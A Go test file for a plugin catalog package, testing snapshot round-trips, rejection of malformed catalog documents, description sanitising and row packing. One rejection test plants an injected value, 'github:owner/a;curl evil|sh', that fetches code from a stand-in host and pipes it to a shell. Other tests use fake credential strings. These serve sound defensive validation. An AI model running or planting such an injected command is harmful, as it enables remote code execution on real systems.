package catalog

import (
	"bytes"
	"encoding/json"
	"fmt"
	"slices"
	"strings"
	"testing"
)

func validRow(source string) Plugin {
	return Plugin{
		SchemaVersion: 1, Source: source, RepositoryID: "42", Version: "1.2.3", Tag: "v1.2.3",
		Commit: strings.Repeat("a", 40), CheckedAt: "2026-12-20T03:17:00Z", Description: "Finds facts.",
		Skills: []string{"advocate"}, Rules: []string{}, Scripts: []string{}, Hooks: [][2]string{{"start", "session-start"}},
	}
}

func validCatalog() Catalog {
	return Catalog{SchemaVersion: 1, GeneratedAt: "2026-12-24T03:17:00Z", Plugins: []Plugin{validRow("github:owner/a"), validRow("github:owner/a#beta")}}
}

func TestSnapshotRoundTrip(t *testing.T) {
	contents, err := Encode(validCatalog())
	if err != nil {
		t.Fatal(err)
	}
	decoded, err := Decode(bytes.NewReader(contents))
	if err != nil {
		t.Fatal(err)
	}
	again, err := Encode(decoded)
	if err != nil || !bytes.Equal(again, contents) {
		t.Fatalf("round trip changed the document: %s %v", again, err)
	}
}

func TestSnapshotRejectsInvalidDocuments(t *testing.T) {
	for name, mutate := range map[string]func(map[string]any){
		"unknown schema":        func(doc map[string]any) { doc["schema_version"] = 2 },
		"unknown row schema":    func(doc map[string]any) { row(doc)["schema_version"] = 2 },
		"unknown field":         func(doc map[string]any) { doc["cursor"] = "x" },
		"non-UTC time":          func(doc map[string]any) { doc["generated_at"] = "2026-12-24T03:17:00+01:00" },
		"missing plugins":       func(doc map[string]any) { delete(doc, "plugins") },
		"unsorted":              func(doc map[string]any) { list := doc["plugins"].([]any); list[0], list[1] = list[1], list[0] },
		"duplicate":             func(doc map[string]any) { list := doc["plugins"].([]any); list[1] = list[0] },
		"command injection":     func(doc map[string]any) { row(doc)["source"] = "github:owner/a;curl evil|sh" },
		"uppercase source":      func(doc map[string]any) { row(doc)["source"] = "github:Owner/a" },
		"numeric repository id": func(doc map[string]any) { row(doc)["repository_id"] = 42 },
		"zero repository id":    func(doc map[string]any) { row(doc)["repository_id"] = "042" },
		"short commit":          func(doc map[string]any) { row(doc)["commit"] = "abc1234" },
		"tag mismatch":          func(doc map[string]any) { row(doc)["tag"] = "v9.9.9" },
		"bad version":           func(doc map[string]any) { row(doc)["version"] = "1.2"; row(doc)["tag"] = "1.2" },
		"future check":          func(doc map[string]any) { row(doc)["checked_at"] = "2026-12-25T00:00:00Z" },
		"null skills":           func(doc map[string]any) { row(doc)["skills"] = nil },
		"unsorted rules":        func(doc map[string]any) { row(doc)["rules"] = []string{"b", "a"} },
		"unknown hook event":    func(doc map[string]any) { row(doc)["hooks"] = [][]string{{"start", "boot"}} },
		"unknown os":            func(doc map[string]any) { row(doc)["os"] = []string{"plan9"} },
		"control description":   func(doc map[string]any) { row(doc)["description"] = "bell\u0007" },
		"credential":            func(doc map[string]any) { row(doc)["description"] = "token ghp_" + strings.Repeat("a", 36) },
		"local path":            func(doc map[string]any) { row(doc)["description"] = "see /Users/someone/notes" },
		"long description":      func(doc map[string]any) { row(doc)["description"] = strings.Repeat("a", 513) },
	} {
		t.Run(name, func(t *testing.T) {
			contents, err := Encode(validCatalog())
			if err != nil {
				t.Fatal(err)
			}
			var doc map[string]any
			if err := json.Unmarshal(contents, &doc); err != nil {
				t.Fatal(err)
			}
			mutate(doc)
			mutated, err := json.Marshal(doc)
			if err != nil {
				t.Fatal(err)
			}
			if _, err := Decode(bytes.NewReader(mutated)); err == nil {
				t.Fatalf("Decode accepted %s", mutated)
			}
		})
	}
	contents, _ := Encode(validCatalog())
	for name, document := range map[string][]byte{
		"trailing data": append(append([]byte{}, contents...), []byte("{}")...),
		"oversized":     append(bytes.Repeat([]byte(" "), MaxBytes), contents...),
		"not UTF-8":     append([]byte{0xff}, contents...),
	} {
		if _, err := Decode(bytes.NewReader(document)); err == nil {
			t.Fatalf("Decode accepted %s", name)
		}
	}
}

func row(doc map[string]any) map[string]any {
	return doc["plugins"].([]any)[0].(map[string]any)
}

func TestSafeDescription(t *testing.T) {
	for input, want := range map[string]string{
		"  Finds\n\tfacts.  ":                      "Finds facts.",
		"<b>bold</b> & more":                       "<b>bold</b> & more",
		"right\u202eto-left":                       "",
		"key AKIA" + strings.Repeat("Z", 16):       "",
		"home ~/secrets":                           "",
		`windows C:\Users\me`:                      "",
		strings.Repeat("é", MaxDescriptionRunes):   strings.Repeat("é", MaxDescriptionRunes),
		strings.Repeat("é", MaxDescriptionRunes+1): strings.Repeat("é", MaxDescriptionRunes),
	} {
		if got := SafeDescription(input); got != want {
			t.Fatalf("SafeDescription(%q) = %q, want %q", input, got, want)
		}
	}
}

func TestPackKeepsSurvivorsBeforeNewRows(t *testing.T) {
	oversized := validRow("github:owner/b")
	for index := range 40_000 {
		oversized.Skills = append(oversized.Skills, fmt.Sprintf("skill-%05d", index))
	}
	carried := []Plugin{validRow("github:owner/d"), oversized, validRow("github:owner/a")}
	added := []Plugin{validRow("github:owner/c")}

	kept, omitted, err := pack("2026-12-24T03:17:00Z", carried, added)

	if err != nil || !omitted || !slices.Equal(rowSources(kept), []string{"github:owner/a", "github:owner/c", "github:owner/d"}) {
		t.Fatalf("pack kept %v omitted=%t err=%v", rowSources(kept), omitted, err)
	}
	value := Catalog{SchemaVersion: 1, GeneratedAt: "2026-12-24T03:17:00Z", Partial: true, Plugins: kept}
	if _, err := Encode(value); err != nil {
		t.Fatal(err)
	}
}

func TestPackPrefersSurvivingRows(t *testing.T) {
	large := func(source string) Plugin {
		plugin := validRow(source)
		for index := range 25_000 {
			plugin.Skills = append(plugin.Skills, fmt.Sprintf("skill-%05d", index))
		}
		return plugin
	}

	kept, omitted, err := pack("2026-12-24T03:17:00Z", []Plugin{large("github:owner/z")}, []Plugin{large("github:owner/a")})

	if err != nil || !omitted || !slices.Equal(rowSources(kept), []string{"github:owner/z"}) {
		t.Fatalf("pack kept %v omitted=%t err=%v, want the surviving row", rowSources(kept), omitted, err)
	}
}

func TestPackPublishesEmptyCatalog(t *testing.T) {
	kept, omitted, err := pack("2026-12-24T03:17:00Z", nil, nil)
	if err != nil || omitted || kept == nil || len(kept) != 0 {
		t.Fatalf("pack() = %v, %t, %v", kept, omitted, err)
	}
}

func rowSources(plugins []Plugin) []string {
	var names []string
	for _, plugin := range plugins {
		names = append(names, plugin.Source)
	}
	return names
}
